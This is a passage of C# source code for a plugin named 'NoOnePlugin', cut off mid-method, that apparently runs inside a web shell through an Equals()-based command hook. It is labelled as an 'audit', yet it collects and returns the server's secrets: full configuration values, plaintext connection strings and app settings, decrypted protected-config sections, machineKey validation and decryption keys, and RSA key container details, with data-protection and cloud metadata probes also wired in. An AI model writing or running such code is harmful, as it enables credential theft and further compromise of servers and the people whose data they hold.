#if NET8_MODERN
#pragma warning disable CA1416, SYSLIB0014
#endif
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.IO.Compression;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Xml;

public sealed class NoOnePlugin
{
    private const int MaxJsonBytes = 196608;
    private const int MaxServices = 512;
    private const int MaxConfigEntries = 2048;
    private const int MaxOverrides = 512;
    private const int MaxKeyFiles = 64;
    private const int MaxKeyFileBytes = 65536;
    private const int MaxConfigFileBytes = 2097152;
    private const int MaxImdsResponseBytes = 131072;

    public override bool Equals(object obj)
    {
        if (object.ReferenceEquals(this, obj)) return true;
        object[] ctx = obj as object[];
        if (ctx == null || ctx.Length < 1) return false;
        string cmd = ctx[0] as string;
        if (cmd == "close") return true;
        if (cmd != "exec" || ctx.Length < 3) return false;
        IDictionary args = ctx[1] as IDictionary;
        IDictionary outMap = ctx[2] as IDictionary;
        if (args == null || outMap == null) return false;
        object hostHook = ctx.Length >= 4 ? ctx[3] : null;
        bool bin = outMap is Dictionary<string, byte[]>;
        try
        {
            Execute(args, outMap, hostHook, bin);
        }
        catch (Exception ex)
        {
            EmitError(outMap, bin, "audit_failed", DescribeException(ex));
        }
        return true;
    }

    public override int GetHashCode() { return 0x444E4341; }

    private static void Execute(IDictionary args, IDictionary outMap, object hostHook, bool bin)
    {
        long t0 = DateTime.UtcNow.Ticks / TimeSpan.TicksPerMillisecond;
        string action = ArgStr(args, "action", "").Trim().ToLowerInvariant();
        if (action.Length == 0) action = "audit";

        if (!IsValidAction(action))
        {
            EmitError(outMap, bin, "invalid_action", "unsupported action: " + action);
            return;
        }

        string appPath = ArgStr(args, "app_path", "").Trim();
        string configPath = ArgStr(args, "config_path", "").Trim();
        bool includeCloud = ArgBool(args, "include_cloud", true);
        int timeoutMs = Clamp(ArgInt(args, "timeout_ms", 10000), 1000, 30000);
        string allowedRootsRaw = ArgStr(args, "allowed_roots", "");
        List<string> allowedRoots = ParseAllowedRoots(allowedRootsRaw);
        string imdsOverride = ArgStr(args, "imds_url", "").Trim();

        if (configPath.Length > 0 && !IsWithinAllowedRoots(configPath, allowedRoots))
        {
            EmitError(outMap, bin, "path_not_allowed", "config_path is outside allowed_roots");
            return;
        }

        List<string> warnings = new List<string>();
        object httpContext;
        object services;
        string hostKind = ResolveHostContext(hostHook, out httpContext, out services);

        Dictionary<string, object> runtimeInfo = BuildRuntimeInfo(hostKind);
        Dictionary<string, object> rootDoc = new Dictionary<string, object>();
        rootDoc["runtime"] = runtimeInfo;

        int configCount = 0;
        int protectedSectionCount = 0;
        bool machineKeyPresent = false;
        int dpKeyCount = 0;
        int iisSiteCount = 0;
        bool k8sDetected = false;
        string cloudProvider = "";

        if (action == "audit" || action == "aspnetcore_config")
        {
            Dictionary<string, object> sec = AuditAspNetCoreConfig(services, warnings, out configCount);
            rootDoc["aspnetcore_config"] = sec;
        }
        if (action == "audit" || action == "protected_config")
        {
            Dictionary<string, object> sec = AuditProtectedConfig(appPath, configPath, allowedRoots, warnings, out protectedSectionCount);
            rootDoc["protected_config"] = sec;
        }
        if (action == "audit" || action == "machine_key")
        {
            Dictionary<string, object> sec = AuditMachineKey(appPath, configPath, allowedRoots, warnings, out machineKeyPresent);
            rootDoc["machine_key"] = sec;
        }
        if (action == "audit" || action == "data_protection")
        {
            Dictionary<string, object> sec = AuditDataProtection(services, allowedRoots, warnings, out dpKeyCount);
            rootDoc["data_protection"] = sec;
        }
        if (action == "audit" || action == "iis_config")
        {
            Dictionary<string, object> sec = AuditIisConfig(action == "iis_config" ? configPath : "", allowedRoots, warnings, out iisSiteCount);
            rootDoc["iis_config"] = sec;
        }
        if (action == "cloud_k8s" || (action == "audit" && includeCloud))
        {
            Dictionary<string, object> sec = AuditCloudK8s(allowedRoots, timeoutMs, imdsOverride, warnings, out k8sDetected, out cloudProvider);
            rootDoc["cloud_k8s"] = sec;
        }

        long elapsed = (DateTime.UtcNow.Ticks / TimeSpan.TicksPerMillisecond) - t0;
        if (elapsed < 0) elapsed = 0;
        rootDoc["warnings"] = warnings;
        rootDoc["truncated"] = false;
        rootDoc["elapsed_ms"] = elapsed;

        bool truncated = false;
        string json = SerializeWithinBudget(rootDoc, out truncated);

        byte[] utf8 = Encoding.UTF8.GetBytes(json);
        byte[] wire = utf8;
        string z = "raw";
        if (utf8.Length > 512)
        {
            byte[] gz = GzipBytes(utf8);
            if (gz != null && gz.Length < utf8.Length)
            {
                wire = gz;
                z = "g";
            }
        }

        PutStr(outMap, bin, "ok", "1");
        PutStr(outMap, bin, "z", z);
        outMap["d"] = wire;
        PutStr(outMap, bin, "action", action);
        PutStr(outMap, bin, "host_kind", hostKind);
        PutStr(outMap, bin, "framework", Convert.ToString(runtimeInfo["framework"], CultureInfo.InvariantCulture) ?? "");
        PutStr(outMap, bin, "config_count", configCount.ToString(CultureInfo.InvariantCulture));
        PutStr(outMap, bin, "protected_section_count", protectedSectionCount.ToString(CultureInfo.InvariantCulture));
        PutStr(outMap, bin, "machine_key_present", machineKeyPresent ? "1" : "0");
        PutStr(outMap, bin, "data_protection_key_count", dpKeyCount.ToString(CultureInfo.InvariantCulture));
        PutStr(outMap, bin, "iis_site_count", iisSiteCount.ToString(CultureInfo.InvariantCulture));
        PutStr(outMap, bin, "k8s_detected", k8sDetected ? "1" : "0");
        PutStr(outMap, bin, "cloud_provider", cloudProvider);
        PutStr(outMap, bin, "truncated", truncated ? "1" : "0");
    }

    private static bool IsValidAction(string action)
    {
        return action == "audit"
            || action == "aspnetcore_config"
            || action == "protected_config"
            || action == "machine_key"
            || action == "data_protection"
            || action == "iis_config"
            || action == "cloud_k8s";
    }

    private static string ResolveHostContext(object hostHook, out object httpContext, out object services)
    {
        httpContext = null;
        services = null;
        string hostKind = "";

        if (hostHook != null)
        {
            object[] kindOut = new object[2];
            try
            {
                if (hostHook.Equals(new object[] { "container_host_kind", kindOut }))
                {
                    hostKind = (kindOut[0] as string ?? "").Trim().ToLowerInvariant();
                }
            }
            catch { }

            object[] ctxOut = new object[2];
            try
            {
                if (hostHook.Equals(new object[] { "container_context", ctxOut }))
                {
                    httpContext = ctxOut[0];
                    services = ctxOut[1];
                }
            }
            catch { }
        }

        if (httpContext == null)
        {
            Type webCtxType = ResolveType("System.Web.HttpContext",
                "System.Web.HttpContext, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a",
                "System.Web.HttpContext, System.Web, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a");
            if (webCtxType != null)
            {
                httpContext = GetStaticMember(webCtxType, "Current");
            }
        }

        if (services == null && httpContext != null)
        {
            services = GetMember(httpContext, "RequestServices");
        }

        if (hostKind.Length == 0)
        {
            if (services != null || ResolveType("Microsoft.AspNetCore.Http.HttpContext") != null) hostKind = "aspnet_core";
            else if (ResolveType("System.Web.HttpContext",
                "System.Web.HttpContext, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a",
                "System.Web.HttpContext, System.Web, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a") != null)
                hostKind = "iis_aspnet";
            else hostKind = "dotnet";
        }
        return hostKind;
    }

    private static Dictionary<string, object> BuildRuntimeInfo(string hostKind)
    {
        Dictionary<string, object> info = new Dictionary<string, object>();
        info["language"] = "dotnet";
        info["version"] = Environment.Version.ToString();
        info["framework"] = DetectFrameworkDescription();
        info["os"] = DetectOsDescription();
        info["arch"] = DetectArch();
        info["host_kind"] = hostKind;
        try
        {
            Process proc = Process.GetCurrentProcess();
            info["process_name"] = proc.ProcessName ?? "";
            info["process_id"] = proc.Id;
        }
        catch
        {
            info["process_name"] = "";
            info["process_id"] = 0;
        }
        info["base_directory"] = SafeBaseDirectory();
        try { info["app_domain"] = AppDomain.CurrentDomain.FriendlyName ?? ""; }
        catch { info["app_domain"] = ""; }
        return info;
    }

    private static string DetectFrameworkDescription()
    {
        try
        {
            Type ri = ResolveType("System.Runtime.InteropServices.RuntimeInformation");
            if (ri != null)
            {
                string desc = Convert.ToString(GetStaticMember(ri, "FrameworkDescription"), CultureInfo.InvariantCulture);
                if (!string.IsNullOrEmpty(desc)) return desc;
            }
        }
        catch { }
        try
        {
            Type mono = Type.GetType("Mono.Runtime", false);
            if (mono != null)
            {
                MethodInfo m = mono.GetMethod("GetDisplayName", BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic);
                if (m != null)
                {
                    string v = m.Invoke(null, null) as string;
                    if (!string.IsNullOrEmpty(v)) return "Mono " + v;
                }
                return "Mono " + Environment.Version.ToString();
            }
        }
        catch { }
        return ".NET Framework " + Environment.Version.ToString();
    }

    private static string DetectOsDescription()
    {
        try
        {
            Type ri = ResolveType("System.Runtime.InteropServices.RuntimeInformation");
            if (ri != null)
            {
                string desc = Convert.ToString(GetStaticMember(ri, "OSDescription"), CultureInfo.InvariantCulture);
                if (!string.IsNullOrEmpty(desc)) return desc;
            }
        }
        catch { }
        return Environment.OSVersion.ToString();
    }

    private static string DetectArch()
    {
        try
        {
            Type ri = ResolveType("System.Runtime.InteropServices.RuntimeInformation");
            if (ri != null)
            {
                object arch = GetStaticMember(ri, "ProcessArchitecture");
                if (arch != null)
                {
                    string s = arch.ToString().ToLowerInvariant();
                    if (s == "x64") return "amd64";
                    if (s == "x86") return "x86";
                    if (s == "arm64") return "arm64";
                    return s;
                }
            }
        }
        catch { }
        return IntPtr.Size == 8 ? "amd64" : "x86";
    }

    // ==================== 1. ASP.NET Core IServiceProvider & IConfigurationRoot ====================

    private static Dictionary<string, object> AuditAspNetCoreConfig(object services, List<string> warnings, out int configCount)
    {
        configCount = 0;
        Dictionary<string, object> result = new Dictionary<string, object>();
        List<object> serviceList = new List<object>();
        List<object> providerList = new List<object>();
        List<object> entryList = new List<object>();
        List<object> overrideList = new List<object>();

        result["available"] = services != null;
        result["service_provider_type"] = services != null ? (services.GetType().FullName ?? services.GetType().Name) : "";
        result["services_total"] = 0;
        result["services"] = serviceList;
        result["configuration_available"] = false;
        result["providers"] = providerList;
        result["entry_count"] = 0;
        result["entries"] = entryList;
        result["raw_overrides"] = overrideList;

        if (services == null) return result;

        object rootServices = ResolveRootProviderObject(services);
        int servicesTotal = 0;
        try
        {
            ExtractServiceDescriptors(rootServices ?? services, serviceList, out servicesTotal);
        }
        catch (Exception ex)
        {
            warnings.Add("aspnetcore_config service descriptors: " + DescribeException(ex));
        }
        result["services_total"] = servicesTotal;

        object configObj = ResolveServiceByTypeName(services, "Microsoft.Extensions.Configuration.IConfiguration");
        if (configObj == null && rootServices != null && !object.ReferenceEquals(rootServices, services))
        {
            configObj = ResolveServiceByTypeName(rootServices, "Microsoft.Extensions.Configuration.IConfiguration");
        }
        if (configObj == null)
        {
            configObj = ResolveServiceByTypeName(services, "Microsoft.Extensions.Configuration.IConfigurationRoot");
        }
        if (configObj == null) return result;

        result["configuration_available"] = true;
        List<object> providerObjs = new List<object>();
        try
        {
            IEnumerable rawProviders = GetMember(configObj, "Providers") as IEnumerable;
            if (rawProviders != null)
            {
                int idx = 0;
                foreach (object prov in rawProviders)
                {
                    if (prov == null) continue;
                    providerObjs.Add(prov);
                    providerList.Add(DescribeConfigProvider(idx++, prov));
                }
            }
        }
        catch (Exception ex)
        {
            warnings.Add("aspnetcore_config providers: " + DescribeException(ex));
        }

        try
        {
            WalkConfigurationSections(configObj, providerObjs, entryList, overrideList, 0);
        }
        catch (Exception ex)
        {
            warnings.Add("aspnetcore_config walk: " + DescribeException(ex));
        }

        configCount = entryList.Count;
        result["entry_count"] = configCount;
        return result;
    }

    private static object ResolveRootProviderObject(object services)
    {
        if (services == null) return null;
        object root = GetMember(services, "RootProvider");
        if (root != null) return root;
        root = GetMember(services, "_root");
        if (root != null) return root;
        return services;
    }

    private static void ExtractServiceDescriptors(object provider, List<object> dest, out int totalCount)
    {
        totalCount = 0;
        if (provider == null) return;
        object factory = GetMember(provider, "CallSiteFactory") ?? GetMember(provider, "_callSiteFactory");
        if (factory == null) return;
        IEnumerable descriptors = (GetMember(factory, "Descriptors") ?? GetMember(factory, "_descriptors")) as IEnumerable;
        if (descriptors == null) return;

        foreach (object desc in descriptors)
        {
            if (desc == null) continue;
            totalCount++;
            if (dest.Count >= MaxServices) continue;

            Type svcType = GetMember(desc, "ServiceType") as Type;
            Type implType = GetMember(desc, "ImplementationType") as Type;
            object implInst = GetMember(desc, "ImplementationInstance");
            object implFactory = GetMember(desc, "ImplementationFactory");
            object lifetime = GetMember(desc, "Lifetime");

            string implName = "";
            if (implType != null) implName = implType.FullName ?? implType.Name;
            else if (implInst != null) implName = implInst.GetType().FullName ?? implInst.GetType().Name;
            else if (implFactory != null) implName = "factory";

            Dictionary<string, object> item = new Dictionary<string, object>();
            item["service_type"] = svcType != null ? (svcType.FullName ?? svcType.Name) : "";
            item["implementation_type"] = implName;
            item["lifetime"] = lifetime != null ? lifetime.ToString() : "";
            dest.Add(item);
        }
    }

    private static Dictionary<string, object> DescribeConfigProvider(int index, object provider)
    {
        Dictionary<string, object> item = new Dictionary<string, object>();
        Type pt = provider.GetType();
        item["index"] = index;
        item["type"] = pt.FullName ?? pt.Name;
        object source = GetMember(provider, "Source");
        string path = source != null ? MemberStr(source, "Path") : "";
        if (path.Length == 0) path = MemberStr(provider, "Path");
        item["path"] = path;
        string prefix = MemberStr(provider, "Prefix", "_prefix");
        if (prefix.Length == 0 && source != null) prefix = MemberStr(source, "Prefix");
        item["prefix"] = prefix;
        if (source != null)
        {
            object opt = GetMember(source, "Optional");
            if (opt is bool) item["optional"] = (bool)opt;
            object rel = GetMember(source, "ReloadOnChange");
            if (rel is bool) item["reload_on_change"] = (bool)rel;
        }
        return item;
    }

    private static void WalkConfigurationSections(
        object configNode,
        List<object> providers,
        List<object> entries,
        List<object> overrides,
        int depth)
    {
        if (configNode == null || depth > 32 || entries.Count >= MaxConfigEntries) return;
        IEnumerable children = InvokeMethod(configNode, "GetChildren") as IEnumerable;
        if (children == null) return;

        foreach (object child in children)
        {
            if (child == null || entries.Count >= MaxConfigEntries) break;
            string path = MemberStr(child, "Path");
            object valObj = GetMember(child, "Value");
            if (valObj != null && path.Length > 0)
            {
                string valStr = Convert.ToString(valObj, CultureInfo.InvariantCulture) ?? "";
                string winningProvider = "";
                bool foundWinner = false;
                for (int i = providers.Count - 1; i >= 0; i--)
                {
                    string pv;
                    if (!TryProviderGet(providers[i], path, out pv)) continue;
                    string pName = providers[i].GetType().Name;
                    if (!foundWinner)
                    {
                        winningProvider = pName;
                        foundWinner = true;
                    }
                    else if (overrides.Count < MaxOverrides)
                    {
                        Dictionary<string, object> ov = new Dictionary<string, object>();
                        ov["key"] = path;
                        ov["provider"] = pName;
                        ov["value"] = pv ?? "";
                        overrides.Add(ov);
                    }
                }
                Dictionary<string, object> entry = new Dictionary<string, object>();
                entry["key"] = path;
                entry["value"] = valStr;
                entry["provider"] = winningProvider;
                entries.Add(entry);
            }
            WalkConfigurationSections(child, providers, entries, overrides, depth + 1);
        }
    }

    private static bool TryProviderGet(object provider, string key, out string val)
    {
        val = null;
        if (provider == null) return false;
        try
        {
            MethodInfo m = provider.GetType().GetMethod(
                "TryGet",
                BindingFlags.Instance | BindingFlags.Public,
                null,
                new Type[] { typeof(string), typeof(string).MakeByRefType() },
                null);
            if (m == null) return false;
            object[] callArgs = new object[] { key, null };
            object okObj = m.Invoke(provider, callArgs);
            if (okObj is bool && (bool)okObj)
            {
                val = callArgs[1] as string;
                return true;
            }
        }
        catch { }
        return false;
    }

    // ==================== 2. ProtectedConfigurationSection & RSA Key Container ====================

    private static Dictionary<string, object> AuditProtectedConfig(
        string appPath,
        string explicitConfigPath,
        List<string> allowedRoots,
        List<string> warnings,
        out int protectedCount)
    {
        protectedCount = 0;
        Dictionary<string, object> result = new Dictionary<string, object>();
        List<object> providers = new List<object>();
        List<object> sections = new List<object>();
        List<object> containers = new List<object>();
        Dictionary<string, object> plaintextConnStrings = new Dictionary<string, object>();
        Dictionary<string, object> plaintextAppSettings = new Dictionary<string, object>();

        string targetConfig = ResolveTargetConfigPath(explicitConfigPath);
        bool diskAllowed = true;
        if (targetConfig.Length > 0 && explicitConfigPath.Length == 0 && !IsWithinAllowedRoots(targetConfig, allowedRoots))
        {
            diskAllowed = false;
            result["web_config_skipped"] = "outside_allowed_roots";
        }

        result["config_path"] = targetConfig;
        result["config_exists"] = diskAllowed && targetConfig.Length > 0 && File.Exists(targetConfig);
        result["default_provider"] = "";
        result["providers"] = providers;
        result["protected_sections"] = sections;
        result["connection_strings"] = plaintextConnStrings;
        result["app_settings"] = plaintextAppSettings;
        result["rsa_containers"] = containers;

        List<string> discoveredContainers = new List<string>();
        Dictionary<string, bool> containerMachineFlags = new Dictionary<string, bool>(StringComparer.OrdinalIgnoreCase);
        discoveredContainers.Add("NetFrameworkConfigurationKey");
        containerMachineFlags["NetFrameworkConfigurationKey"] = true;

        if (diskAllowed && targetConfig.Length > 0 && File.Exists(targetConfig))
        {
            try
            {
                XmlDocument doc = LoadXmlSafe(targetConfig);
                if (doc != null)
                {
                    ParseProtectedConfigXml(doc, result, providers, sections, plaintextConnStrings, plaintextAppSettings, discoveredContainers, containerMachineFlags);
                }
            }
            catch (Exception ex)
            {
                warnings.Add("protected_config xml parse: " + DescribeException(ex));
            }
        }

        try
        {
            InspectManagedConfigurationSections(appPath, explicitConfigPath, diskAllowed, sections, plaintextConnStrings, plaintextAppSettings, warnings);
        }
        catch (Exception ex)
        {
            warnings.Add("protected_config ConfigurationManager: " + DescribeException(ex));
        }

        for (int i = 0; i < discoveredContainers.Count; i++)
        {
            string cname = discoveredContainers[i];
            bool useMachine = !containerMachineFlags.ContainsKey(cname) || containerMachineFlags[cname];
            containers.Add(ProbeRsaKeyContainer(cname, useMachine));
        }

        string machineKeysDir = GetMachineKeysDirectory();
        result["machine_keys_dir"] = machineKeysDir;
        if (machineKeysDir.Length > 0)
        {
            if (!IsWithinAllowedRoots(machineKeysDir, allowedRoots))
            {
                result["machine_keys_skipped"] = "outside_allowed_roots";
                result["machine_keys_readable"] = false;
            }
            else
            {
                result["machine_keys_readable"] = CanListDirectory(machineKeysDir);
            }
        }
        else
        {
            result["machine_keys_readable"] = false;
        }

        protectedCount = sections.Count;
        return result;
    }

    private static void ParseProtectedConfigXml(
        XmlDocument doc,
        Dictionary<string, object> result,
        List<object> providers,
        List<object> sections,
        Dictionary<string, object> connStrings,
        Dictionary<string, object> appSettings,
        List<string> discoveredContainers,
        Dictionary<string, bool> containerMachineFlags)
    {
        XmlNode cpd = doc.SelectSingleNode("//configProtectedData");
        if (cpd != null)
        {
            string defProv = XmlAttr(cpd, "defaultProvider");
            if (defProv.Length > 0) result["default_provider"] = defProv;
            XmlNodeList adds = cpd.SelectNodes("providers/add");
            if (adds != null)
            {
                foreach (XmlNode add in adds)
                {
                    Dictionary<string, object> p = new Dictionary<string, object>();
                    string name = XmlAttr(add, "name");
                    string kcn = XmlAttr(add, "keyContainerName");
                    string umc = XmlAttr(add, "useMachineContainer");
                    p["name"] = name;
                    p["type"] = XmlAttr(add, "type");
                    p["key_container_name"] = kcn;
                    p["use_machine_container"] = umc;
                    p["csp_provider_name"] = XmlAttr(add, "cspProviderName");
                    p["use_oaep"] = XmlAttr(add, "useOAEP");
                    providers.Add(p);
                    if (kcn.Length > 0 && !ContainsOrdinalIgnoreCase(discoveredContainers, kcn))
                    {
                        discoveredContainers.Add(kcn);
                        containerMachineFlags[kcn] = !string.Equals(umc, "false", StringComparison.OrdinalIgnoreCase);
                    }
                }
            }
        }

        XmlNodeList encNodes = doc.SelectNodes("//*[local-name()='EncryptedData']");
        if (encNodes != null)
        {
            foreach (XmlNode enc in encNodes)
            {
                XmlNode parent = enc.ParentNode;
                string secPath = BuildXmlNodePath(parent);
                string protProv = XmlAttr(parent, "configProtectionProvider");
                Dictionary<string, object> sec = new Dictionary<string, object>();
                sec["section_path"] = secPath;
                sec["is_protected"] = true;
                sec["protection_provider"] = protProv;
                sec["raw_encrypted_xml"] = parent != null ? parent.OuterXml : enc.OuterXml;
                sec["decrypted_xml"] = "";
                sec["source"] = "xml";
                sections.Add(sec);
            }
        }

        XmlNodeList csAdds = doc.SelectNodes("//connectionStrings/add");
        if (csAdds != null)
        {
            foreach (XmlNode node in csAdds)
            {
                string n = XmlAttr(node, "name");
                string cs = XmlAttr(node, "connectionString");
                if (n.Length > 0 && cs.Length > 0) connStrings[n] = cs;
            }
        }

        XmlNodeList asAdds = doc.SelectNodes("//appSettings/add");
        if (asAdds != null)
        {
            foreach (XmlNode node in asAdds)
            {
                string k = XmlAttr(node, "key");
                string v = XmlAttr(node, "value");
                if (k.Length > 0) appSettings[k] = v;
            }
        }
    }

    private static void InspectManagedConfigurationSections(
        string appPath,
        string explicitConfigPath,
        bool diskAllowed,
        List<object> sections,
        Dictionary<string, object> connStrings,
        Dictionary<string, object> appSettings,
        List<string> warnings)
    {
        if (!diskAllowed && explicitConfigPath.Length == 0) return;
        object config = OpenManagedConfiguration(appPath, explicitConfigPath);
        if (config != null)
        {
            object rootGroup = GetMember(config, "RootSectionGroup");
            if (rootGroup != null)
            {
                WalkConfigurationGroup(rootGroup, "", sections);
            }
            object cfgCsSec = GetMember(config, "ConnectionStrings");
            IEnumerable cfgCsColl = cfgCsSec != null ? GetMember(cfgCsSec, "ConnectionStrings") as IEnumerable : null;
            if (cfgCsColl != null)
            {
                foreach (object item in cfgCsColl)
                {
                    if (item == null) continue;
                    string n = MemberStr(item, "Name");
                    string cs = MemberStr(item, "ConnectionString");
                    if (n.Length > 0 && cs.Length > 0) connStrings[n] = cs;
                }
            }
            object cfgAsSec = GetMember(config, "AppSettings");
            IEnumerable cfgAsColl = cfgAsSec != null ? GetMember(cfgAsSec, "Settings") as IEnumerable : null;
            if (cfgAsColl != null)
            {
                foreach (object item in cfgAsColl)
                {
                    if (item == null) continue;
                    string k = MemberStr(item, "Key");
                    string v = MemberStr(item, "Value");
                    if (k.Length > 0) appSettings[k] = v;
                }
            }
        }

        Type cmType = ResolveConfigurationManagerType();
        if (cmType != null && explicitConfigPath.Length == 0)
        {
            IEnumerable csColl = GetStaticMember(cmType, "ConnectionStrings") as IEnumerable;
            if (csColl != null)
            {
                foreach (object item in csColl)
                {
                    if (item == null) continue;
                    string n = MemberStr(item, "Name");
                    string cs = MemberStr(item, "ConnectionString");
                    if (n.Length > 0 && cs.Length > 0) connStrings[n] = cs;
                }
            }
            object appColl = GetStaticMember(cmType, "AppSettings");
            if (appColl != null)
            {
                string[] allKeys = GetMember(appColl, "AllKeys") as string[];
                if (allKeys != null)
                {
                    for (int i = 0; i < allKeys.Length; i++)
                    {
                        string k = allKeys[i];
                        if (string.IsNullOrEmpty(k)) continue;
                        object val = InvokeIndexer(appColl, k);
                        appSettings[k] = Convert.ToString(val, CultureInfo.InvariantCulture) ?? "";
                    }
                }
            }
        }
    }

    private static void WalkConfigurationGroup(object group, string prefix, List<object> sections)
    {
        if (group == null) return;
        IEnumerable secs = GetMember(group, "Sections") as IEnumerable;
        if (secs != null)
        {
            foreach (object sec in secs)
            {
                if (sec == null) continue;
                object info = GetMember(sec, "SectionInformation");
                if (info == null) continue;
                bool isProtected = MemberBool(info, "IsProtected");
                if (!isProtected) continue;

                string name = MemberStr(info, "SectionName");
                if (name.Length == 0)
                {
                    string n = MemberStr(info, "Name");
                    name = prefix.Length > 0 ? (prefix + "/" + n) : n;
                }
                object protProv = GetMember(info, "ProtectionProvider");
                string provName = protProv != null ? MemberStr(protProv, "Name") : "";

                string rawXml = "";
                string decErr = "";
                try
                {
                    rawXml = Convert.ToString(InvokeMethod(info, "GetRawXml"), CultureInfo.InvariantCulture) ?? "";
                }
                catch (Exception ex)
                {
                    decErr = DescribeException(ex);
                }

                Dictionary<string, object> existing = FindSectionByPath(sections, name);
                if (existing == null)
                {
                    existing = new Dictionary<string, object>();
                    existing["section_path"] = name;
                    existing["is_protected"] = true;
                    existing["protection_provider"] = provName;
                    existing["raw_encrypted_xml"] = "";
                    sections.Add(existing);
                }
                if (provName.Length > 0) existing["protection_provider"] = provName;
                existing["decrypted_xml"] = rawXml;
                existing["is_declared"] = MemberBool(info, "IsDeclared");
                existing["is_locked"] = MemberBool(info, "IsLocked");
                existing["source"] = "configuration_manager";
                if (decErr.Length > 0) existing["decrypt_error"] = decErr;
            }
        }

        IEnumerable groups = GetMember(group, "SectionGroups") as IEnumerable;
        if (groups != null)
        {
            foreach (object child in groups)
            {
                if (child == null) continue;
                string gName = MemberStr(child, "Name");
                string nextPrefix = prefix.Length > 0 ? (prefix + "/" + gName) : gName;
                WalkConfigurationGroup(child, nextPrefix, sections);
            }
        }
    }

    private static Dictionary<string, object> FindSectionByPath(List<object> sections, string path)
    {
        for (int i = 0; i < sections.Count; i++)
        {
            Dictionary<string, object> d = sections[i] as Dictionary<string, object>;
            if (d != null && string.Equals(Convert.ToString(d["section_path"], CultureInfo.InvariantCulture), path, StringComparison.OrdinalIgnoreCase))
                return d;
        }
        return null;
    }

    private static Dictionary<string, object> ProbeRsaKeyContainer(string containerName, bool useMachine)
    {
        Dictionary<string, object> item = new Dictionary<string, object>();
        item["container_name"] = containerName;
        item["use_machine_store"] = useMachine;
        item["exists"] = false;
        item["accessible"] = false;
        item["exportable"] = false;
        item["unique_container_name"] = "";
        item["key_size"] = 0;
        item["provider_name"] = "";
        item["error"] = "";

        try
        {
            CspParameters csp = new CspParameters(1);
            csp.KeyContainerName = containerName;
            csp.Flags = CspProviderFlags.UseExistingKey | (useMachine ? CspProviderFlags.UseMachineKeyStore : CspProviderFlags.NoFlags);
            using (RSACryptoServiceProvider rsa = new RSACryptoServiceProvider(csp))
            {
                item["exists"] = true;
                item["accessible"] = true;
                item["key_size"] = rsa.KeySize;
                try
                {
                    CspKeyContainerInfo info = rsa.CspKeyContainerInfo;
                    if (info != null)
                    {
                        item["exportable"] = info.Exportable;
                        item["unique_container_name"] = info.UniqueKeyContainerName ?? "";
                        item["provider_name"] = info.ProviderName ?? "";
                    }
                }
                catch { }
            }
        }
        catch (PlatformNotSupportedException ex)
        {
            item["error"] = ex.Message;
        }
        catch (CryptographicException ex)
        {
            item["error"] = ex.Message;
        }
        catch (Exception ex)
        {
            item["error"] = DescribeException(ex);
        }
        return item;
    }

    // ==================== 3. MachineKey & ViewState MAC Audit ====================

    private static Dictionary<string, object> AuditMachineKey(
        string appPath,
        string explicitConfigPath,
        List<string> allowedRoots,
        List<string> warnings,
        out bool present)
    {
        present = false;
        Dictionary<string, object> result = new Dictionary<string, object>();
        result["present"] = false;
        result["validation_key"] = "";
        result["decryption_key"] = "";
        result["validation"] = "";
        result["decryption"] = "";
        result["compatibility_mode"] = "";
        result["enable_view_state_mac"] = "";
        result["view_state_encryption_mode"] = "";
        result["validate_request"] = "";
        result["autogen_validation_key_hex"] = "";
        result["autogen_decryption_key_hex"] = "";
        result["source"] = "";

        string targetConfig = ResolveTargetConfigPath(explicitConfigPath);
        bool diskAllowed = explicitConfigPath.Length > 0 || targetConfig.Length == 0 || IsWithinAllowedRoots(targetConfig, allowedRoots);

        if (diskAllowed && targetConfig.Length > 0 && File.Exists(targetConfig))
        {
            try
            {
                XmlDocument doc = LoadXmlSafe(targetConfig);
                if (doc != null)
                {
                    XmlNode mk = doc.SelectSingleNode("//system.web/machineKey");
                    if (mk != null)
                    {
                        result["validation_key"] = XmlAttr(mk, "validationKey");
                        result["decryption_key"] = XmlAttr(mk, "decryptionKey");
                        result["validation"] = XmlAttr(mk, "validation");
                        result["decryption"] = XmlAttr(mk, "decryption");
                        result["compatibility_mode"] = XmlAttr(mk, "compatibilityMode");
                        result["source"] = "xml";
                        present = true;
                    }
                    XmlNode pages = doc.SelectSingleNode("//system.web/pages");
                    if (pages != null)
                    {
                        string mac = XmlAttr(pages, "enableViewStateMac");
                        string enc = XmlAttr(pages, "viewStateEncryptionMode");
                        string vr = XmlAttr(pages, "validateRequest");
                        if (mac.Length > 0) result["enable_view_state_mac"] = mac;
                        if (enc.Length > 0) result["view_state_encryption_mode"] = enc;
                        if (vr.Length > 0) result["validate_request"] = vr;
                    }
                }
            }
            catch (Exception ex)
            {
                warnings.Add("machine_key xml parse: " + DescribeException(ex));
            }
        }

        try
        {
            object mkSec = GetSectionViaWebConfig("system.web/machineKey", appPath, explicitConfigPath, diskAllowed);
            if (mkSec != null)
            {
                string vk = MemberStr(mkSec, "ValidationKey");
                string dk = MemberStr(mkSec, "DecryptionKey");
                string val = MemberStr(mkSec, "Validation");
                string dec = MemberStr(mkSec, "Decryption");
                string cmp = MemberStr(mkSec, "CompatibilityMode");
                if (vk.Length > 0) result["validation_key"] = vk;
                if (dk.Length > 0) result["decryption_key"] = dk;
                if (val.Length > 0) result["validation"] = val;
                if (dec.Length > 0) result["decryption"] = dec;
                if (cmp.Length > 0) result["compatibility_mode"] = cmp;
                result["source"] = "web_configuration_manager";
                present = true;

                ProbeRuntimeAutoGenKeys(mkSec, result);
            }

            object pagesSec = GetSectionViaWebConfig("system.web/pages", appPath, explicitConfigPath, diskAllowed);
            if (pagesSec != null)
            {
                string mac = MemberStr(pagesSec, "EnableViewStateMac");
                string enc = MemberStr(pagesSec, "ViewStateEncryptionMode");
                string vr = MemberStr(pagesSec, "ValidateRequest");
                if (mac.Length > 0) result["enable_view_state_mac"] = mac;
                if (enc.Length > 0) result["view_state_encryption_mode"] = enc;
                if (vr.Length > 0) result["validate_request"] = vr;
            }
        }
        catch (Exception ex)
        {
            warnings.Add("machine_key section read: " + DescribeException(ex));
        }

        try
        {
